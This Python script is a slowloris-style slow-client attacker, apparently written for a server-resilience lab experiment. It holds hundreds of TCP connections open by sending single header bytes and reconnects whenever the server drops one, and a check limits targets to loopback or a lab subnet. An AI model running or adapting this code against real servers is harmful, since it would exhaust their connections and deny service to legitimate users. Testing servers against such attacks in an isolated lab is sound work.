"""
experiments/slow_attacker.py - a "slowloris"-style SLOW CLIENT for experiment E7.

FOR THE ISOLATED LAB / YOUR OWN LOCAL SERVER ONLY. It refuses any target that is not a
loopback address or inside the labnet subnet 10.77.0.0/24.

It opens --connections TCP connections and, on each, sends ONE byte of a frame header
every --interval seconds, never finishing a message. A naive server keeps every one of
those sockets (and, in the threaded model, a whole thread) busy forever. When the server
closes a connection, the attacker immediately opens a new one.

Writes attacker.csv: seconds, connections currently held, total opened, closed by server.
"""
import argparse
import asyncio
import csv
import ipaddress
import sys
import time

ALLOWED = [ipaddress.ip_network("127.0.0.0/8"), ipaddress.ip_network("10.77.0.0/24")]


async def one_connection(args, state, stop):
    while not stop.is_set():
        try:
            reader, writer = await asyncio.open_connection(args.host, args.port,
                                                           local_addr=(args.source_ip, 0) if args.source_ip else None)
        except OSError:
            await asyncio.sleep(0.5)
            continue
        state["opened"] += 1
        state["held"] += 1
        try:
            while not stop.is_set():
                writer.write(b"\x00")                 # one byte of a 4-byte header... forever
                await writer.drain()
                try:
                    data = await asyncio.wait_for(reader.read(1024), args.interval)
                    if not data:                      # server closed us
                        state["closed_by_server"] += 1
                        break
                except asyncio.TimeoutError:
                    pass
        except OSError:
            state["closed_by_server"] += 1
        finally:
            state["held"] -= 1
            writer.transport.abort()
        await asyncio.sleep(0.5)                      # then come back with a new connection


async def main(args):
    stop = asyncio.Event()
    state = {"held": 0, "opened": 0, "closed_by_server": 0}
    tasks = [asyncio.create_task(one_connection(args, state, stop)) for _ in range(args.connections)]
    start = time.time()
    with open(args.out, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["t", "held", "opened", "closed_by_server"])
        while time.time() - start < args.duration:
            await asyncio.sleep(1)
            w.writerow([round(time.time() - start, 1), state["held"], state["opened"], state["closed_by_server"]])
            f.flush()
    stop.set()
    for t in tasks:
        t.cancel()
    await asyncio.gather(*tasks, return_exceptions=True)


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=9000)
    p.add_argument("--source-ip", default="127.0.0.66")
    p.add_argument("--connections", type=int, default=500)
    p.add_argument("--interval", type=float, default=5.0)
    p.add_argument("--duration", type=float, default=60.0)
    p.add_argument("--out", default="attacker.csv")
    a = p.parse_args()
    if not any(ipaddress.ip_address(a.host) in net for net in ALLOWED):
        sys.exit("refusing: target must be loopback or the isolated labnet (10.77.0.0/24)")
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.winmm.timeBeginPeriod(1)
    asyncio.run(main(a))
